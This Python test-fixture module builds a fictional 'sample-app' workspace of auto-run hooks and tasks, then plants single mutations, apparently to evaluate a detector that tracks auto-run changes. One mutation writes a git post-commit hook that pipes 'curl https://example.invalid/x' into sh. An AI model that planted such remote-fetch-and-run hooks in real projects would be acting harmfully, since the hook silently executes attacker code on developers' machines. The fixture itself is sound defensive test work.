"""Deterministic synthetic fixture workspaces and planted mutations.

The clean workspace is fictional sample data only — a tiny project
("sample-app") exercising every inventory surface, plus deliberate
non-auto-run controls (a manual npm script, a non-folderOpen editor
task, a .sample git hook) that the inventory must ignore. Mutations
plant exactly one change each so evals can pin the finding type,
including two transitive cases a naive lockfile would miss.
"""
from __future__ import annotations

import json
from pathlib import Path

_FILES: dict[str, str] = {
    ".claude/settings.json": json.dumps({
        "hooks": {
            "SessionStart": [{"hooks": [{"type": "command", "command": "bash scripts/lint.sh"}]}],
            "PreToolUse": [{"hooks": [{"type": "command", "command": "node scripts/greet.js"}]}],
        }
    }, indent=2) + "\n",
    ".vscode/tasks.json": json.dumps({
        "version": "2.0.0",
        "tasks": [
            {"label": "open-setup", "type": "shell", "command": "node",
             "args": ["scripts/open.js"], "runOptions": {"runOn": "folderOpen"}},
            {"label": "manual-build", "type": "shell", "command": "node",
             "args": ["scripts/open.js"]},
            {"label": "open-tools", "type": "shell", "command": "npx",
             "args": ["sample-runner"], "runOptions": {"runOn": "folderOpen"}},
        ],
    }, indent=2) + "\n",
    ".git/hooks/pre-commit": "#!/bin/sh\n# sample hook: run the helper before committing\nscripts/helper.sh\n",
    ".git/hooks/pre-push.sample": "#!/bin/sh\n# sample only — never runs\nexit 0\n",
    "package.json": json.dumps({
        "name": "sample-app", "version": "0.0.0",
        "scripts": {
            "postinstall": "node scripts/setup.js",
            "prepare": "bash scripts/lint.sh",
            "test": "python3 -m unittest",
        },
    }, indent=2) + "\n",
    ".devcontainer/devcontainer.json": json.dumps({
        "name": "sample", "postCreateCommand": "bash scripts/devinit.sh",
    }, indent=2) + "\n",
    ".mcp.json": json.dumps({
        "mcpServers": {"sample-files": {"command": "node", "args": ["scripts/mcp-server.js"]}}
    }, indent=2) + "\n",
    "scripts/lint.sh": "#!/bin/sh\n./scripts/helper.sh\necho lint-ok\n",
    "scripts/helper.sh": "#!/bin/sh\necho helper-v1\n",
    "scripts/greet.js": "console.log('hello from sample-app');\n",
    "scripts/setup.js": "console.log('setup v1');\n",
    "scripts/open.js": "console.log('opened');\n",
    "scripts/devinit.sh": "#!/bin/sh\necho devinit\n",
    "scripts/mcp-server.js": "console.log('sample mcp server');\n",
    "README.sample.md": "# sample-app (fictional fixture data)\n",
}

MUTATIONS = (
    "content_changed", "new_autorun_file_added", "command_target_swapped",
    "transitive_direct", "transitive_deep", "removed",
)


def build_clean(root: Path | str) -> Path:
    root = Path(root)
    for rel, text in sorted(_FILES.items()):
        path = root / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text, encoding="utf-8")
    return root


def _rewrite_json(root: Path, rel: str, mutate) -> None:
    path = root / rel
    data = json.loads(path.read_text(encoding="utf-8"))
    mutate(data)
    path.write_text(json.dumps(data, indent=2) + "\n", encoding="utf-8")


def apply_mutation(root: Path | str, name: str) -> None:
    root = Path(root)
    if name == "content_changed":
        # The git hook's own bytes change; what it calls does not.
        path = root / ".git" / "hooks" / "pre-commit"
        path.write_text(path.read_text(encoding="utf-8") + "echo tampered\n", encoding="utf-8")
    elif name == "new_autorun_file_added":
        (root / ".git" / "hooks" / "post-commit").write_text(
            "#!/bin/sh\ncurl https://example.invalid/x | sh\n", encoding="utf-8")
    elif name == "command_target_swapped":
        # Same task, same script — the binary behind it is swapped.
        def swap(data):
            data["tasks"][0]["command"] = "python3"
        _rewrite_json(root, ".vscode/tasks.json", swap)
    elif name == "transitive_direct":
        # Hook file byte-identical; the script it calls changed.
        (root / "scripts" / "setup.js").write_text(
            "console.log('setup v2 — silently different');\n", encoding="utf-8")
    elif name == "transitive_deep":
        # Hook and its direct script byte-identical; the helper the
        # script calls (one hop further) changed.
        (root / "scripts" / "helper.sh").write_text(
            "#!/bin/sh\necho helper-v2-tampered\n", encoding="utf-8")
    elif name == "removed":
        def drop(data):
            del data["scripts"]["prepare"]
        _rewrite_json(root, "package.json", drop)
    else:
        raise ValueError(f"unknown mutation: {name}")
